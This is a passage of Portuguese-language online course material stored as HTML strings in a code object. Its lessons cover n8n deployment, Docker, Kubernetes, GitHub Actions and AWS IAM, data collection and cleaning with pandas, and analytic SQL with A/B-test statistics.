# N8N_RUNNERS_ENABLED=true</pre>
<h2>Integração com código próprio</h2>
<p>Quando o gargalo é regra de negócio complexa, o n8n chama seu serviço: exponha uma API interna (Node, Go, Python) e o fluxo a consome via HTTP Request; ou execute um script direto no nó Code quando a lógica é curta. Proteja o acesso a variáveis de ambiente no nó Code em produção, limite timeouts e trate qualquer retorno externo como não confiável — valide schema antes de usar. O n8n orquestra; seu código decide. Essa fronteira clara mantém ambos auditáveis.</p>
<div class="tip">💡 O mercado de automação explodiu com IA: toda empresa quer automatizar e quase ninguém sabe. Quatro semanas de estudo focado colocam você na frente de 95% dos concorrentes — e o primeiro cliente sai do seu próprio trabalho automatizado.</div>
<div class="tip">⚠ Perder a N8N_ENCRYPTION_KEY é perder todas as credenciais guardadas nos nós. Guarde-a num cofre fora do servidor, com backup testado, antes do primeiro cliente.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Monte um RAG no n8n (embeddings + vector store + AI Agent) respondendo três perguntas sobre um documento seu, com escalação para humano.</li>
<li>Extraia um sub-workflow reutilizável (“Criar Lead”) chamado por dois fluxos diferentes.</li>
<li>Suba o Compose com Postgres e Caddy em VPS ou VM, configure a chave de criptografia e valide o backup.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>AI Agent com vector store entrega RAG sem código, com escopo e escalação para humano.</li>
<li>Sub-workflows, nomenclatura e sticky notes transformam espaguete em arquitetura mantível.</li>
<li>Produção séria é Compose com Postgres, Caddy HTTPS, chave de criptografia e backup.</li>
<li>Modo queue com Redis e workers resolve alto volume sem reescrever fluxos.</li>
<li>Seu código entra via API interna; o n8n orquestra e a regra de negócio decide.</li>
</ul>`,
'dv-1': `<p><strong>Nesta aula, você vai aprender containers do zero absoluto: o problema que o Docker mata (“funciona na minha máquina”), VM versus container, os comandos essenciais do dia a dia, um Dockerfile profissional multi-stage, boas práticas de imagem pequena e usuário não-root, e um Docker Compose completo com banco e healthcheck.</strong></p>
<h2>O problema que o Docker resolve</h2>

<pre># O antes e o depois:
# Antes: "instala o Node 18, a lib X versao Y, define a variavel Z..."
#        -&gt; tres maquinas, tres comportamentos, deploy de sexta a noite
# Depois: docker build -t minha-app .
#         docker push registro/minha-app:1.0.0
#         qualquer maquina: docker run registro/minha-app:1.0.0
#         mesmo comportamento, sempre (a caixa nao muda)</pre>
<h2>VM versus container: o que muda de verdade</h2>
<p>Máquina virtual emula um computador inteiro: hardware virtualizado, sistema operacional completo, gigabytes de imagem e boot em minutos. Container é um <strong>processo isolado que compartilha o kernel do host</strong> — namespaces e cgroups dão a ilusão de máquina própria com megabytes de imagem e boot em milissegundos. O preço dessa leveza é a fronteira: containers Linux não rodam Windows e vice-versa, e todos compartilham o mesmo kernel. Para quase todo serviço web moderno, o container é a unidade certa.</p>
<pre># VM:      hardware virtual + SO completo (GBs, minutos de boot, isolamento forte)
# Container: processo isolado no kernel do host (MBs, milissegundos)
# Docker = a ferramenta amigavel para criar e operar containers Linux

# Primeiros comandos (bancada real):
docker run -d -p 8080:80 --name meu-nginx nginx:1.25-alpine
docker ps
docker logs -f meu-nginx
docker exec -it meu-nginx sh
docker stop meu-nginx &amp;&amp; docker rm meu-nginx</pre>
<h2>Comandos essenciais do dia a dia</h2>
<p>Você usa uma dúzia de comandos em 95% do tempo. <strong>Build</strong> cria a imagem a partir do Dockerfile; <strong>run</strong> sobe um container; <strong>ps</strong> lista o que está vivo; <strong>logs</strong> mostra a saída; <strong>exec</strong> abre um shell dentro; <strong>stop/rm</strong> encerram; <strong>images</strong> e <strong>system df</strong> cuidam do disco. Em projetos multi-serviço, o <strong>Compose</strong> declara tudo num YAML e sobe com um comando. Domine esses e o resto é consulta ocasional.</p>
<pre># Ciclo completo de vida:
docker build -t minha-app:1.0.0 .
docker run -d --rm -p 3000:3000 --name app minha-app:1.0.0
docker ps -a
docker logs --tail 50 app
docker exec -it app sh
docker stop app
docker images
docker system df
docker system prune -f   # cuidado: limpa o que nao esta em uso</pre>
<h2>Dockerfile profissional: multi-stage e cache</h2>

<pre># Dockerfile multi-stage Node (producao):
# ---- estagio de build ----
# FROM node:20-alpine AS build
# WORKDIR /app
# COPY package.json package-lock.json ./
# RUN npm ci
# COPY . .
# RUN npm run build
#
# ---- estagio final (runtime) ----
# FROM node:20-alpine
# WORKDIR /app
# COPY --from=build /app/dist ./dist
# COPY package.json package-lock.json ./
# RUN npm ci --omit=dev &amp;&amp; npm cache clean --force
# USER node
# EXPOSE 3000
# HEALTHCHECK --interval=30s --timeout=3s #   CMD wget -qO- http://127.0.0.1:3000/health || exit 1
# CMD ["node", "dist/main.js"]</pre>
<h2>Boas práticas que separam profissional de tutorial</h2>
<ul>
<li><strong>Imagem pequena:</strong> <code>alpine</code>/<code>slim</code>; nginx oficial completo passa de 200MB, o alpine fica abaixo de 50MB.</li>
<li><strong>.dockerignore:</strong> <code>node_modules</code>, <code>.git</code>, <code>.env</code> fora do contexto de build.</li>
<li><strong>Segredos nunca na imagem:</strong> variáveis de ambiente injetadas, vault ou secrets do orquestrador.</li>
<li><strong>Uma tag por versão:</strong> <code>minha-app:1.2.3</code>, nunca só <code>latest</code> em produção.</li>
<li><strong>Healthcheck declarado:</strong> <code>HEALTHCHECK CMD curl -f http://localhost/health</code> para o orquestrador saber quando a volta é real.</li>
</ul>
<pre># .dockerignore minimo e saudavel:
# node_modules
# dist
# .git
# .env
# *.md
# .vscode

# Scan de vulnerabilidades na imagem (trivy):
trivy image minha-app:1.0.0
# Corrija CRITICAL/HIGH antes do push; reescaneie a cada dependência nova</pre>
<h2>Docker Compose: a stack completa num arquivo</h2>
<p>Quase nenhum sistema é um container só: há API, banco, cache e fila. O <strong>Compose</strong> declara serviços, redes, volumes e dependências num YAML versionável. Conceitos que importam: <strong>volumes</strong> persistem dados além da vida do container (banco mora em volume, nunca na camada da imagem); <strong>depends_on com condition service_healthy</strong> espera o banco responder de verdade antes da API subir; <strong>environment</strong> injeta configuração sem embutir segredo no código.</p>
<pre># docker-compose.yml (API + Postgres com saude):
# services:
#   api:
#     build: .
#     ports: ["3000:3000"]
#     environment:
#       DB_URL: postgres://app:segredo@db:5432/app
#     depends_on:
#       db:
#         condition: service_healthy
#   db:
#     image: postgres:16-alpine
#     environment:
#       POSTGRES_USER: app
#       POSTGRES_PASSWORD: segredo
#       POSTGRES_DB: app
#     volumes: [pgdata:/var/lib/postgresql/data]
#     healthcheck:
#       test: ["CMD-SHELL", "pg_isready -U app"]
#       interval: 5s
#       timeout: 3s
#       retries: 10
# volumes:
#   pgdata:</pre>
<div class="tip">💡 Volumes para dados (banco!), imagens para código. Trate container como gado, não como pet: se ele morrer, outro sobe igualzinho pela mesma imagem — nada de “entrar e consertar na mão” em produção.</div>
<div class="tip">⚠ Segredo no Dockerfile ou na imagem vai parar no registro e em todos os clones. Variável de ambiente injetada na subida, nunca embutida no build.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Crie um Dockerfile multi-stage para uma API Node ou Python sua, com usuário não-root e healthcheck.</li>
<li>Suba API + Postgres com Compose, volume persistente e <code>depends_on: service_healthy</code>; derrube o banco e observe a API.</li>
<li>Escaneie sua imagem com Trivy e corrija o primeiro HIGH encontrado, documentando a troca.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Docker mata o “funciona na minha máquina” com uma caixa imutável e reproduzível.</li>
<li>Container compartilha o kernel do host: leve e rápido, diferente da VM completa.</li>
<li>Build, run, ps, logs, exec e Compose resolvem 95% do dia a dia.</li>
<li>Dockerfile profissional é multi-stage, com cache inteligente e usuário não-root.</li>
<li>Compose declara a stack; dados vivem em volumes e segredos entram por ambiente.</li>
</ul>`,
'dv-2': `<p><strong>Nesta aula, você vai aprender o Kubernetes conceitual e prático: o que o orquestrador faz por você, pods, deployments, services, ingress e namespaces, um manifesto completo com recursos e probes, os comandos kubectl do dia a dia, o self-healing como filosofia, quando o k8s não vale a pena e a trilha até a certificação CKA.</strong></p>
<h2>O que o Kubernetes faz (e por que ele existe)</h2>

<h2>Conceitos fundamentais em uma passada</h2>
<ul>
<li><strong>Pod:</strong> a menor unidade — um ou mais containers que compartilham rede e volume. Sempre efêmero.</li>
<li><strong>Deployment:</strong> gerencia réplicas de pods: quantos, com qual imagem, como atualizar e voltar.</li>
<li><strong>Service:</strong> endereço de rede estável que balanceia entre os pods vivos (o IP do pod muda; o do Service, não).</li>
<li><strong>Ingress:</strong> porta de entrada HTTP/S externa roteando por domínio e caminho até os Services.</li>
<li><strong>ConfigMap/Secret:</strong> configuração comum e segredos desacoplados da imagem.</li>
<li><strong>Namespace:</strong> isolamento lógico — dev, staging e prod no mesmo cluster sem se misturar.</li>
<li><strong>Node:</strong> cada máquina física ou virtual do cluster.</li>
</ul>
<pre># Vocabulario minimo, sem enrolacao:
# Pod        = unidade executavel (1+ containers)
# Deployment = receita de pods: replicas, update, rollback
# Service    = IP/DNS estavel + balanceamento interno
# Ingress    = roteamento HTTP externo (dominio -&gt; service)
# Namespace  = fronteira logica (dev | staging | prod)
# Node       = maquina do cluster (plane control + workers)</pre>
<h2>Manifesto completo: deployment com recursos e probes</h2>
<p>O Kubernetes é declarativo: você descreve o estado desejado em YAML e o sistema converge para ele — com imagem versionada, <strong>requests/limits</strong>, <strong>livenessProbe</strong> e <strong>readinessProbe</strong>.</p>
<pre># deployment-api.yaml (manifesto completo):
# apiVersion: apps/v1 | kind: Deployment | metadata: name api, ns producao
# spec.replicas: 3 | selector/template labels: app=api
# containers[0]: name api, image registry.empresa.com/api:1.2.3, port 3000
# resources.requests: memory 128Mi, cpu 100m
#           livenessProbe:
#             httpGet: { path: /health, port: 3000 }
#             initialDelaySeconds: 10
#           readinessProbe:
#             httpGet: { path: /ready, port: 3000 }
#             periodSeconds: 5
#           envFrom:
#             - configMapRef: { name: api-config }
#             - secretRef: { name: api-secret }</pre>
<pre># Service + Ingress minimos (a porta publica):
# apiVersion: v1
# kind: Service
# metadata: { name: api, namespace: producao }
# spec:
#   selector: { app: api }
#   ports: [{ port: 80, targetPort: 3000 }]
# ---
# apiVersion: networking.k8s.io/v1
# kind: Ingress
# metadata: { name: api, namespace: producao }
# spec:
#   tls:
#     - hosts: [api.empresa.com]
#       secretName: api-tls
#   rules:
#     - host: api.empresa.com
#       http:
#         paths:
#           - path: /
#             pathType: Prefix
#             backend:
#               service: { name: api, port: { number: 80 } }</pre>
<h2>kubectl do dia a dia: operar e depurar</h2>
<p>Noventa por cento da operação é <code>get</code>, <code>describe</code>, <code>logs</code>, <code>apply</code> e <code>rollout</code>. Quebrou? Ordem: <code>get pods</code>, <code>describe pod</code>, <code>logs</code>, <code>exec</code> com cautela — e <code>rollout undo</code> sem vergonha.</p>
<pre># Operacao diaria no cluster de laboratorio (kind/minikube):
kubectl get pods -n producao -o wide
kubectl get deploy,svc,ingress -n producao
kubectl describe pod -l app=api -n producao
kubectl logs -f deploy/api -n producao --tail=100
kubectl exec -it deploy/api -n producao -- sh
kubectl apply -f deployment-api.yaml
kubectl rollout status deploy/api -n producao
kubectl rollout undo deploy/api -n producao
kubectl scale deploy/api -n producao --replicas=5</pre>
<h2>Self-healing: a mágica é um loop de reconciliação</h2>
<p>O coração do Kubernetes é o <strong>reconciliation loop</strong>: controladores comparam eternamente o estado atual com o desejado e agem para convergir. Pod morreu? Outro sobe. Nó caiu? Os pods migram para nós saudáveis. LivenessProbe falhou? O container reinicia. Readiness falhou? Sai do balanceamento até voltar. Você não opera eventos; você declara intenções. É o mesmo princípio do termostato: defina 22 graus e o sistema luta eternamente contra o desvio — só que para infraestrutura inteira.</p>
<pre># O que acontece sozinho (você so declara):
# Pod morto            -&gt; novo pod criado na hora
# Node fora do ar       -&gt; pods reagendados em outros nos
# Liveness falhou       -&gt; container reiniciado
# Readiness falhou      -&gt; removido do Service ate recuperar
# Recurso estourado     -&gt; limits matam o excesso, nao o vizinho
#
# Sua parte: probes honestos, requests realistas, imagem versionada</pre>
<h2>Quando Kubernetes NÃO vale a pena</h2>
<ul>
<li><strong>App pequena em um servidor:</strong> Docker Compose ou um PaaS (Render, Railway, Fly) entrega em minutos.</li>
<li><strong>Equipe sem especialista:</strong> k8s exige rede, storage, rede de serviços e upgrades — complexidade é custo contínuo.</li>
<li><strong>Cluster gerenciado caro:</strong> EKS/GKE/AKS + observabilidade podem superar o benefício no estágio inicial.</li>
</ul>
<p>O Kubernetes se paga com escala, múltiplos serviços e deploys frequentes; antes disso, simplicidade vence.</p>
<div class="tip">💡 Kubernetes é a habilidade de infraestrutura mais bem paga — e a mais temida. Quem domina Docker sólido + k8s básico (pod, deployment, service, kubectl) já está no topo de uma fatia enorme do mercado. A ordem importa: Docker primeiro, sempre.</div>
<div class="tip">⚠ Sem requests e sem limites de recurso, um pod mal-comportado pode derrubar o nó inteiro. Declare sempre os dois, ou o vizinho paga pela sua fome de CPU.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Suba um cluster local (kind ou minikube), aplique um Deployment de 3 réplicas com probes e observe o self-healing matando um pod.</li>
<li>Publique uma versão quebrada de propósito e execute o rollback com <code>rollout undo</code> cronometrando o processo.</li>
<li>Escreva um parágrafo defendendo Compose versus Kubernetes para uma startup de cinco pessoas — com critérios, não com fé.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Kubernetes orquestra containers em escala declarando o estado desejado.</li>
<li>Pod, Deployment, Service, Ingress e Namespace são o vocabulário mínimo operacional.</li>
<li>Manifesto sério tem imagem versionada, requests/limits e probes de liveness e readiness.</li>
<li>kubectl get, describe, logs, apply e rollout cobrem operar, depurar e retroceder.</li>
<li>Self-healing é reconciliação contínua entre estado atual e desejado.</li>
<li>Para app pequena, Compose ou PaaS costumam vencer em simplicidade e custo.</li>
</ul>`,
'dv-3': `<p><strong>Nesta aula, você vai aprender a fechar o ciclo DevOps: CI/CD com GitHub Actions ponta a ponta, os modelos de nuvem IaaS, PaaS, SaaS e FaaS, os serviços AWS que importam primeiro, IAM como segurança número um, observabilidade com SLOs e FinOps para não tomar susto na fatura.</strong></p>
<h2>CI/CD: o pipeline que torna deploy entediante</h2>

<h2>GitHub Actions: um pipeline real em YAML</h2>
<p>O GitHub Actions executa workflows a partir de arquivos YAML no repositório. O desenho profissional separa jobs: primeiro <strong>testa</strong>, depois publica a imagem (com tag do commit, nunca só <code>latest</code>) e dispara o deploy. Segredos vivem nos <em>secrets</em> do repositório, nunca no YAML versionado. Concurrency cancelando runs antigos, cache de dependências e matriz de versões são refinamentos que aparecem naturalmente quando o volume cresce.</p>
<pre># .github/workflows/deploy.yml (pipeline real):
# name: deploy
# on:
#   push:
#     branches: [main]
# jobs:
#   test:
#     runs-on: ubuntu-latest
#     steps:
#       - uses: actions/checkout@v4
#       - uses: actions/setup-node@v4
#         with: { node-version: "20", cache: npm }
#       - run: npm ci
#       - run: npm test
#       - run: npm run build
#   deploy:
#     needs: test
#     runs-on: ubuntu-latest
#     environment: producao
#     steps:
#       - uses: actions/checkout@v4
#       - run: docker build -t registro.empresa.com/api:\${{ github.sha }} .
#       - run: docker push registro.empresa.com/api:\${{ github.sha }}
#       # proximo passo: atualizar o servico no destino (ECS/k8s/SSH)</pre>
<pre># Gatilhos e protecoes uteis:
# on.pull_request: roda testes SEM publicar imagem (seguranca)
# concurrency: cancela execucao antiga do mesmo branch
# permissions: conteudo somente-leitura por padrao (least privilege)
# environment: producao exige aprovacao manual de um revisor</pre>
<h2>Modelos de nuvem: quem cuida do quê</h2>
<ul>
<li><strong>IaaS:</strong> EC2 e VPC — você administra sistema operacional, patch e aplicação.</li>
<li><strong>PaaS:</strong> Elastic Beanstalk, Render, Railway — você empurra código; o provedor cuida do resto.</li>
<li><strong>SaaS:</strong> GitHub, Notion, e-mail corporativo — software pronto, só assinar e usar.</li>
<li><strong>FaaS/Serverless:</strong> Lambda e Cloud Functions — código por evento, sem servidor visível.</li>
</ul>
<p>A pergunta econômica é sempre de responsabilidade dividida: quanto mais alto na pilha, menos você opera e mais paga por execução. O modelo de preço é <strong>pague pelo que usa</strong>, o oposto do datacenter próprio comprado por capacidade máxima. Isso premia elasticidade — e pune esquecimento, porque recurso ligado também é recurso cobrado.</p>
<h2>AWS: os serviços que importam primeiro</h2>
<pre># Mapa AWS essencial (guarde este esqueleto):
# Compute:  EC2 (VM), Lambda (serverless), ECS/EKS (containers)
# Storage:  S3 (objetos/arquivos), EBS (disco de VM)
# Rede:     VPC (rede privada), ALB (balanceador), Route 53 (DNS),
#           CloudFront (CDN)
# Banco:    RDS (relacional gerenciado), DynamoDB (NoSQL)
# Seguranca: IAM (quem pode o que) - o servico mais importante
# Observacao: CloudWatch (logs/metricas), X-Ray/OpenTelemetry (traces)

# Principio de desenho: tudo privado por padrao, publico so por regra explicita</pre>
<h2>IAM: a segurança número um da nuvem</h2>
<p>Na nuvem, o ataque clássico não é invadir o servidor: é <strong>roubar a credencial e virar dono pela API</strong>. Por isso IAM é a segurança número um. Regras inegociáveis: nunca usar o usuário root no dia a dia; usuários e roles com <strong>menor privilégio possível</strong>; MFA obrigatório para humanos; chaves de acesso rotacionadas (ou, melhor, roles temporárias sem chave fixa); e <strong>alarme de orçamento desde o primeiro dia</strong>, porque fatura surpresa é incidente financeiro documentado demais.</p>
<pre># Politica IAM minima ilustrativa (JSON): permitir ler UM bucket
# {
#   "Version": "2012-10-17",
#   "Statement": [{
#     "Sid": "LeituraBucketApp",
#     "Effect": "Allow",
#     "Action": ["s3:GetObject", "s3:ListBucket"],
#     "Resource": [
#       "arn:aws:s3:::app-arquivos",
#       "arn:aws:s3:::app-arquivos/*"
#     ]
#   }]
# }
# Comparar com o erro classico: "Action": "s3:*", "Resource": "*"
# Permissao generosa e o jeito mais rapido de virar manchete.</pre>
<h2>Observabilidade: logs, métricas, traces e SLO</h2>
<p>Observar é enxergar o sistema pelos olhos dele. <strong>Logs</strong> centralizados respondem “o que aconteceu”; <strong>métricas</strong> (Prometheus + Grafana é o padrão) respondem “quanto e com que tendência”; <strong>traces</strong> (OpenTelemetry) seguem uma requisição atravessando serviços. Alertar no sintoma certo é a diferença entre acordar para o incêndio e acordar para “disco a 80%”: alarme bom dispara quando o <strong>SLO</strong> (nível de serviço prometido, ex.: 99,9% de disponibilidade) está queimando o orçamento de erro.</p>
<h2>Custos: a habilidade invisível (FinOps)</h2>
<ul>
<li><strong>Taggear tudo</strong> (time, ambiente, serviço): sem tag, ninguém sabe quem gastou o quê.</li>
<li><strong>Desligar dev fora do expediente:</strong> economia clássica de 60% ou mais na fatura.</li>
<li><strong>Reservar capacidade estável</strong> (Savings Plans/Reserved): desconto real por previsibilidade.</li>
<li><strong>Tratar FinOps como carreira:</strong> há salários altos só para otimizar nuvem alheia.</li>
</ul>
<div class="tip">💡 DevOps não é ferramenta, é cultura: <em>you build it, you run it</em> — quem constrói, opera. Aprenda o ciclo completo (código → teste → deploy → monitor → on-call): é o perfil mais completo e valorizado da engenharia.</div>
<div class="tip">⚠ Conta AWS aberta sem orçamento com alarme está aberta para o susto. Configure o alarme no minuto um, antes do primeiro EC2 — token vazado minerando cripto custa milhares por noite.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Escreva um workflow GitHub Actions com jobs de teste e deploy separados, tag de imagem pelo SHA e secrets fora do YAML.</li>
<li>Desenhe a arquitetura AWS mínima de uma API pública com VPC privada, ALB, RDS e política IAM de menor privilégio.</li>
<li>Defina um SLO para um checkout fictício, um alerta baseado em orçamento de erro e três tags de custo obrigatórias.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>CI/CD transforma deploy em processo repetível: testar, publicar imagem versionada e promover.</li>
<li>IaaS, PaaS, SaaS e FaaS distribuem responsabilidade e modelo de cobrança de formas distintas.</li>
<li>EC2/Lambda, S3, VPC/ALB, RDS e IAM são o esqueleto AWS que resolve a maioria dos casos.</li>
<li>IAM é a segurança número um: menor privilégio, MFA, roles temporárias e alarme de orçamento.</li>
<li>Observabilidade une logs, métricas e traces ao redor de um SLO com orçamento de erro.</li>
<li>FinOps (tags, desligar dev, reservas) evita a fatura surpresa que vira incidente.</li>
</ul>`,
'ds-1': `<p><strong>Nesta aula, você vai aprender o fluxo completo do dado à decisão: coleta por APIs, scraping ético e eventos, os três tipos de dados, a limpeza que consome 80% do trabalho real, a análise exploratória como mapa antes da modelagem, a comunicação que promove analistas e o stack SQL, Python, notebooks e BI.</strong></p>
<h2>O pipeline completo: do caos à decisão</h2>

<pre># O pipeline em uma linha:
# Coleta -&gt; Limpeza -&gt; Exploracao (EDA) -&gt; Modelagem
#        -&gt; Comunicacao -&gt; Acao (a unico motivo de tudo existir)

# Regra empirica do oficio:
# 80% limpeza e preparacao, 20% analise e modelo.
# Quem inverte essa proporcao entrega grafico bonito sobre lixo.</pre>
<h2>Tipos de dados: estruturado, semi e não estruturado</h2>
<ul>
<li><strong>Estruturado:</strong> tabelas com esquema rígido (SQL, CSV) — a imensa maioria dos casos corporativos.</li>
<li><strong>Semiestruturado:</strong> JSON, XML e logs — estrutura flexível, campos variáveis, volume alto.</li>
<li><strong>Não estruturado:</strong> texto livre, imagem, áudio e vídeo — exigem processamento específico (NLP, visão computacional).</li>
</ul>
<p>A primeira pergunta de qualquer projeto é “onde o dado mora e em que formato ele chega?”. Dado já tabulado pede SQL; JSON de API pede achatamento cuidadoso; texto de cliente pede NLP. Escolher a ferramenta antes de conhecer a fonte é como escolher a receita antes de abrir a geladeira.</p>
<h2>Coleta: APIs, scraping ético, eventos e bancos</h2>
<p>As quatro fontes clássicas: <strong>APIs REST</strong> (dados públicos de governos, bolsa, clima, com chave e limites de taxa), <strong>web scraping</strong> (respeitando <code>robots.txt</code>, termos de uso e ritmo de requisições — a versão ética não derruba o site alheio), <strong>webhooks e eventos de produto</strong> (cada clique e compra vira registro) e <strong>bancos de dados</strong> (exports, réplicas de leitura e CDC para mudanças em tempo real). Coletar bem é coletar documentado: fonte, horário, parâmetros e licença de uso.</p>
<pre># Coleta via API REST com requests (Python real):
import requests
resp = requests.get(
    "https://api.exemplo-dados.gov.br/clima",
    params={"cidade": "Sao Paulo", "dias": 7},
    headers={"Authorization": "Bearer TOKEN_DE_LEITURA"},
    timeout=30,
)
resp.raise_for_status()
registros = resp.json()
print("registros recebidos:", len(registros))
# Regra: timeout sempre; retry com backoff; NUNCA token no codigo versionado</pre>
<pre># Scraping responsavel: robots.txt e ritmo educado
import requests, time
robots = requests.get("https://alvo-exemplo.com/robots.txt", timeout=15).text
print(robots[:400])   # leia ANTES de raspar qualquer caminho
time.sleep(2)          # intervalo minimo entre requisicoes no seu script
# Se o Termo de Uso proibe, a etica e a lei mandam parar.</pre>
<h2>Limpeza: os 80% invisíveis do trabalho</h2>

<pre># Limpeza essencial com pandas:
import pandas as pd
df = pd.read_csv("vendas.csv", parse_dates=["data"])
print(df.shape, df.dtypes)
print(df.isna().sum())                 # faltantes por coluna
print("duplicatas por pedido:", df.duplicated(subset=["pedido_id"]).sum())

df = df.drop_duplicates(subset=["pedido_id"])
df["valor"] = pd.to_numeric(df["valor"], errors="coerce")
df["valor"] = df["valor"].fillna(df["valor"].median())
df = df[df["valor"] &gt;= 0]              # regra de negocio explicita
df.to_parquet("vendas_limpo.parquet", index=False)</pre>
<h2>Análise exploratória (EDA): conhecer antes de modelar</h2>

<pre># EDA minima e honesta com pandas:
resumo = df["valor"].describe()
print(resumo)       # count, mean, std, min, 25/50/75%, max

por_mes = (df.assign(mes=df["data"].dt.to_period("M"))
             .groupby("mes")["valor"].sum())
print(por_mes.tail(6))

correlacao = df[["valor", "quantidade", "desconto"]].corr()
print(correlacao.round(2))
# Correlacao alta NAO e causa: e pista para investigar, nunca conclusao</pre>
<h2>Comunicação: a habilidade que te promove</h2>
<p>Analista que não comunica não existe — a melhor análise do mundo, não compreendida, tem o mesmo efeito prático de nenhuma. A regra é começar pela <strong>resposta</strong>, não pela metodologia: “os dados mostram X, então sugiro Y”. Gráfico limpo vence tabela complexa; tendência no tempo vence número isolado; linguagem se adapta à plateia (o mesmo resultado, três versões: executivo, gestor e técnico). Storytelling de dados é contexto → tensão → resolução: onde estávamos, o que mudou, o que fazer agora.</p>
<div class="tip">💡 Ciência de dados é estatística + programação + negócio. Quem tem só uma das três não dura na função. A terceira — entender o negócio — é a mais esquecida nas entrevistas e a que mais diferencia salário.</div>
<h2>Stack do cientista de dados</h2>
<pre># Stack minimo de contratacao real:
# SQL:        obrigatorio em (quase) toda entrevista; window functions incluidas
# Python:     pandas, numpy, matplotlib/seaborn, scikit-learn
# Notebook:   Jupyter — exploracao interativa, NAO e pipeline de producao
# BI:         Power BI, Tableau ou Metabase — dashboards para a empresa
# Versionamento: Git para codigo E definicoes de dados (sim, dados tambem)
# Nuvem/nuvem de dados: S3/ADLS + warehouse (BigQuery/Snowflake/DuckDB)

# SQL de sobrevivencia (contagem por mes, sem janela ainda):
# SELECT date_trunc('month', data) AS mes, COUNT(*) AS pedidos,
#        SUM(valor) AS receita
# FROM vendas GROUP BY 1 ORDER BY 1;</pre>
<div class="tip">⚠ Outlier nem sempre é erro: pode ser fraude, erro operacional ou seu melhor cliente. Investigar antes de apagar é o que distingue limpeza de destruição de evidência.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Colete dados de uma API pública gratuita, salve o bruto intocado e documente fonte, parâmetros e horário.</li>
<li>Limpe um CSV bagunçado com pandas: faltantes, duplicatas, tipos e datas — registrando cada decisão em comentário.</li>
<li>Faça um EDA de uma página (descritivas, série mensal, uma correlação) e termine com três hipóteses testáveis.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>O pipeline vai da coleta à ação; pular a limpeza produz modelo bonito sobre dado podre.</li>
<li>Estruturado, semiestruturado e não estruturado pedem abordagens e ferramentas distintas.</li>
<li>Coleta ética respeita robots.txt, termos de uso, limites de API e guarda o token fora do código.</li>
<li>Limpeza decide faltantes, duplicatas, outliers e formatos — sempre documentando o porquê.</li>
<li>EDA mapeia distribuições e relações e gera as hipóteses que a modelagem testa.</li>
<li>Comunicação começa pela resposta; é ela que transforma análise em decisão e salário.</li>
</ul>`,
'ds-2': `<p><strong>Nesta aula, você vai aprender estatística aplicada e SQL analítico de verdade: window functions e CTEs que resolvem o que GROUP BY não alcança, desenho correto de teste A/B com poder estatístico, correlação versus causalidade sem autoengano, métricas de negócio (retenção, churn, LTV, CAC e coortes) e dashboards executivos que as pessoas realmente abrem.</strong></p>
<h2>SQL analítico: window functions, o poder que faltava</h2>

<pre>-- Window functions: acumulado, media do grupo e ranking
SELECT
  vendedor,
  mes,
  receita,
  SUM(receita)   OVER (PARTITION BY vendedor ORDER BY mes) AS acumulado,
  AVG(receita)   OVER (PARTITION BY vendedor)               AS media_vendedor,
  ROW_NUMBER()   OVER (ORDER BY receita DESC)               AS ranking_geral,
  LAG(receita)   OVER (PARTITION BY vendedor ORDER BY mes)  AS mes_anterior
FROM vendas;

--> PARTITION BY: o grupo de calculo | ORDER BY: a ordem dentro dele
--&gt; A linha NAO some: ela ganha colunas calculadas ao lado</pre>
<pre>-- CTEs em camadas: mensal limpo, depois comparacao temporal
WITH mensal AS (
  SELECT date_trunc('month', data) AS mes,
         SUM(valor)               AS receita
  FROM pedidos
  WHERE status = 'pago'
  GROUP BY 1
)
SELECT
  mes,
  receita,
  LAG(receita) OVER (ORDER BY mes) AS mes_anterior,
  ROUND(100.0 * (receita - LAG(receita) OVER (ORDER BY mes))
        / NULLIF(LAG(receita) OVER (ORDER BY mes), 0), 1) AS variacao_pct
FROM mensal
ORDER BY mes;</pre>
<h2>Teste A/B: o santo graal experimental</h2>

<pre># Tamanho amostral conceitual (poder estatistico):
# Efeito minimo detectavel: +5% na conversao (de 10% para 10,5%)
# Confianca 95% e poder 80% -&gt; milhares de usuarios por grupo
# Ferramenta: calculadoras de poder (statsmodels no Python):
from statsmodels.stats.power import NormalIndPower
from statsmodels.stats.proportion import proportion_effectsize

efeito = proportion_effectsize(0.10, 0.105)   # tamanho de efeito pequeno
analise = NormalIndPower()
n_por_grupo = analise.solve_power(
    effect_size=efeito, alpha=0.05, power=0.80)
print("usuarios por grupo (aprox.):", round(n_por_grupo))</pre>
<pre># Leitura honesta do resultado:
# Grupo A (controle): 1.000 conversoes / 10.000 visitas = 10,0%
# Grupo B (novo):     1.050 conversoes / 10.000 visitas = 10,5%
# Pergunta: a diferenca e maior que o ruido esperado?
# Se p-valor &gt; 0,05: resultado inconclusivo -&gt; NAO promova por "achismo"
# Registre: hipotese, n, duracao, p-valor, decisao e responsavel</pre>
<h2>Correlação versus causalidade: sem autoengano</h2>
<p>Vendas de pizza e afogamentos sobem juntos no verão: correlação altíssima, causa comum (o clima) nenhuma relação direta entre eles. É o exemplo clássico da <strong>variável de confusão</strong>. Correlação é pista; causalidade exige experimento controlado (A/B) ou métodos causais desenhados (diferenças-em-diferenças, regressão com controles bem escolhidos, variáveis instrumentais). A pergunta que salva carreiras: <em>“eu poderia ter causado isso, ou só observei a coincidência?”</em> Quem confunde as duas coisas vende ao negócio uma alavanca que não existe.</p>
<pre># Confusao classica, dissecada:
# Pizza vendida  ^  junto com  ^ Afogamentos  (correlacao ~0,8)
# Causa real: VERAO (confundidor) afeta as duas variaveis
# Intervencao errada: proibir pizza nao reduz afogamentos</pre>
<h2>Métricas de negócio que importam</h2>
<ul>
<li><strong>Retenção:</strong> percentual que volta — a métrica número um de produto saudável.</li>
<li><strong>Churn:</strong> percentual que cancela no período; o espelho da retenção.</li>
<li><strong>LTV:</strong> receita líquida de um cliente ao longo da vida dele.</li>
<li><strong>CAC:</strong> custo para adquirir esse cliente; saúde pede <code>LTV:CAC</code> maior que 3.</li>
<li><strong>Coortes:</strong> análise por grupo de entrada (janeiro, fevereiro), nunca tudo misturado.</li>
